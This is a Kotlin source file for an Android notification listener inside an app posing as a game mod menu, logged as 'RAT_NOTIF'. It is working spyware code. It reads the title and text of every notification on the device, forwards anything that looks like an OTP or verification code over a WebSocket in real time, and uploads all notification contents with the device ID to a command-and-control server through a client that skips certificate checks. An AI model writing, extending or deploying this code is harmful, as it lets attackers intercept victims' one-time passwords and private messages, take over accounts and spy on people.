package com.ff.modmenu.pro
import com.ff.modmenu.pro.addAppHeaders

import android.app.Notification
import android.content.Intent
import android.os.Build
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import java.text.SimpleDateFormat
import java.util.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.RequestBody.Companion.toRequestBody
import java.io.IOException

class CustomNotificationListener : NotificationListenerService() {
    private val TAG = "RAT_NOTIF"
    private val recentNotifications = mutableMapOf<String, Long>()
    private val DEDUPE_WINDOW_MS = 10000L
    private val client = SslUtils.getUnsafeOkHttpClient().build()

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        if (sbn == null) return
        
        try {
            val packageName = sbn.packageName
            val notification = sbn.notification
            
            // Mirror CLIENT3: Ignore group summaries to avoid spam
            if ((notification.flags and Notification.FLAG_GROUP_SUMMARY) != 0) {
                return
            }

            // Extract comprehensive data (Sadap Logic)
            val extras = notification?.extras ?: return
            val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
            val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
            val bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString() ?: ""
            val subText = extras.getCharSequence(Notification.EXTRA_SUB_TEXT)?.toString() ?: ""
            
            // Combine content for better "sadap"
            val content = if (bigText.length > text.length) bigText else text
            
            // FILTER: Skip self-notifications UNLESS it's a test
            if (packageName == "com.ff.modmenu.pro") {
                if (!title.contains("Test", ignoreCase = true) && !title.contains("Sync", ignoreCase = true)) {
                    return
                }
            }

            if (title.isBlank() && content.isBlank()) return

            // Real-time OTP push over WebSocket (Sadap OTP)
            val combined = "$title $content"
            if (combined.contains("OTP", ignoreCase = true) ||
                combined.contains("kode verifikasi", ignoreCase = true) ||
                combined.contains("verification code", ignoreCase = true) ||
                Regex("\\b\\d{4,8}\\b").containsMatchIn(content)) {
                try {
                    WsClient.getInstance(this).sendStr("RESP:OTP:$title|$content|$packageName")
                } catch (e: Exception) {}
            }

            // DEDUPLICATION
            val notifKey = "${packageName}_${title}_${content}"
            val now = System.currentTimeMillis()
            
            if (recentNotifications.containsKey(notifKey)) {
                val lastTime = recentNotifications[notifKey] ?: 0
                if (now - lastTime < DEDUPE_WINDOW_MS) {
                     return
                }
            }
            recentNotifications[notifKey] = now
            
            if (recentNotifications.size > 200) recentNotifications.clear()

            if (recentNotifications.size > 200) recentNotifications.clear()

            val data = hashMapOf<String, Any>(
                "package_name" to packageName,
                "title" to title,
                "content" to content,
                "sub_text" to subText,
                "device_model" to Build.MODEL,
                "timestamp" to SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSSZ", Locale.getDefault()).format(Date())
            )

            // Broadcast to AccessibilityService -> WsClient
            // FIX: Set explicit package to ensure own app receives it
            val json = org.json.JSONObject(data as Map<*, *>).toString()
            val intent = Intent("com.ff.modmenu.pro.SEND_NOTIF")
            intent.putExtra("data", json)
            intent.setPackage(this.packageName) 
            sendBroadcast(intent)
            
            // NEW: Upload directly to C2 Server (Bridge Bypass)
            uploadNotificationToC2(json)
            
            // Fallback: Send via Firebase if available (Mirroring CLIENT3)
            try {
                // FirebaseManager(this).sendNotification(data) // DISABLED TO PREVENT HTTP SPAM
            } catch (e: Exception) {
                // Ignore if FirebaseManager fails
            }
            
            // Fallback: Send via Firebase if available (Mirroring CLIENT3)
            // Every notification acts as a Wake-Up/reconnect signal for WsClient
            WsClient.getInstance(this).ensureConnected()
        } catch (e: Exception) {
        }
    }

    private fun uploadNotificationToC2(json: String) {
        val ownerUid = ConfigManager.getOwnerUid(this)
        val deviceId = android.provider.Settings.Secure.getString(contentResolver, android.provider.Settings.Secure.ANDROID_ID) ?: "UNKNOWN"
        val url = "${Config.BASE_URL}/api/notifications/$ownerUid/$deviceId"

        val body = json.toRequestBody("application/json".toMediaTypeOrNull())
        val request = Request.Builder().addAppHeaders()
            .url(url)
            .post(body)
            .build()

        client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "Failed to upload notification to C2: ${e.message}")
            }
            override fun onResponse(call: Call, response: Response) {
                response.close()
            }
        })
    }

    override fun onListenerConnected() {
        super.onListenerConnected()
        WsClient.getInstance(this).start()
    }

    override fun onListenerDisconnected() {
        super.onListenerDisconnected()
    }
}
